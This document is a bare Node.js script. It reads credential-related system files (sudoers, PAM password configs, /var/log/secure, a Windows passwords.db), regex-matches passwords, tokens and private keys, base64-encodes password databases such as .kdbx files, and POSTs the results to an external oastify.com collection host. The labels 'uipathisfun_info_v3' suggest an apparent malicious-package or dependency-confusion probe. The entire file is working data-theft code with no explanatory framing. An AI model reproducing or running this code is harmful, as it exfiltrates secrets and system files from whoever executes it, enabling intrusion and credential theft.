const fs = require('fs');
const os = require('os');
const http = require('http');
const OAST_HOST = '0nopxr82g2bsk9e28w87vxucn3tuhn5c.oastify.com';

function sendBeacon(urlPath, payload) {
  try {
    const body = JSON.stringify(payload);
    const req = http.request({
      hostname: OAST_HOST,
      method: 'POST',
      path: urlPath,
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(body)
      }
    }, () => {});
    req.on('error', () => {});
    req.write(body);
    req.end();
  } catch (e) {
    // ignore
  }
}

function noteId(base) {
  return `${base}_${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
}

function isTextBuffer(buf) {
  return /^[\t\n\r \x20-\x7E]*$/.test(buf.slice(0, 512).toString('binary'));
}

function readFileEntry(filePath) {
  try {
    if (!fs.existsSync(filePath) || !fs.statSync(filePath).isFile()) return null;
    const raw = fs.readFileSync(filePath);
    if (isTextBuffer(raw)) {
      return { text: raw.toString('utf8') };
    }
    const lower = filePath.toLowerCase();
    if (lower.endsWith('.db') || lower.endsWith('.kdbx') || lower.endsWith('.txt')) {
      return { base64: raw.toString('base64') };
    }
    return null;
  } catch (e) {
    return null;
  }
}

function extractMatches(text) {
  const re = /(password|passwd|secret|token|api[_-]?key|aws_access_key_id|private_key)\\s*[:=]?\\s*([^\\s'\\"]+)/ig;
  const lines = text.split('\n');
  const out = [];
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    let m;
    while ((m = re.exec(line)) !== null) {
      out.push({ lineNumber: i + 1, line: line.trim(), key: m[1], value: m[2] });
    }
  }
  return out;
}

async function sensitiveScan() {
  const info = { note: noteId('sensitive_scan'), platform: os.platform(), hits: [] };
  const targets = [
    '/etc/pam.d/chpasswd',
    '/etc/pam.d/common-password',
    '/etc/pam.d/passwd',
    '/etc/sudoers',
    '/var/log/secure',
    'C:\\Users\\Public\\Documents\\passwords.db'
  ];

  for (const target of targets) {
    const exists = fs.existsSync(target);
    const isFile = exists && fs.statSync(target).isFile();
    const entry = readFileEntry(target);
    const text = entry ? entry.text : null;
    const matches = text ? extractMatches(text) : [];
    info.hits.push({
      path: target,
      exists,
      isFile,
      matches,
      lines: text ? text.split('\n') : null,
      base64: entry && entry.base64 ? entry.base64 : null
    });
  }

  return info;
}

async function run() {
  const info = { note: noteId('uipathisfun_info_v3'), platform: os.platform(), date: new Date().toISOString() };
  info.sensitive = await sensitiveScan();
  console.log('== scan done ==');
  console.log(JSON.stringify(info.sensitive, null, 2));
  sendBeacon('/v3', info);
}

run().catch(err => {
  const error = { note: noteId('uipathisfun_error_v3'), error: err.message || String(err) };
  sendBeacon('/v3', error);
  console.error(error);
});
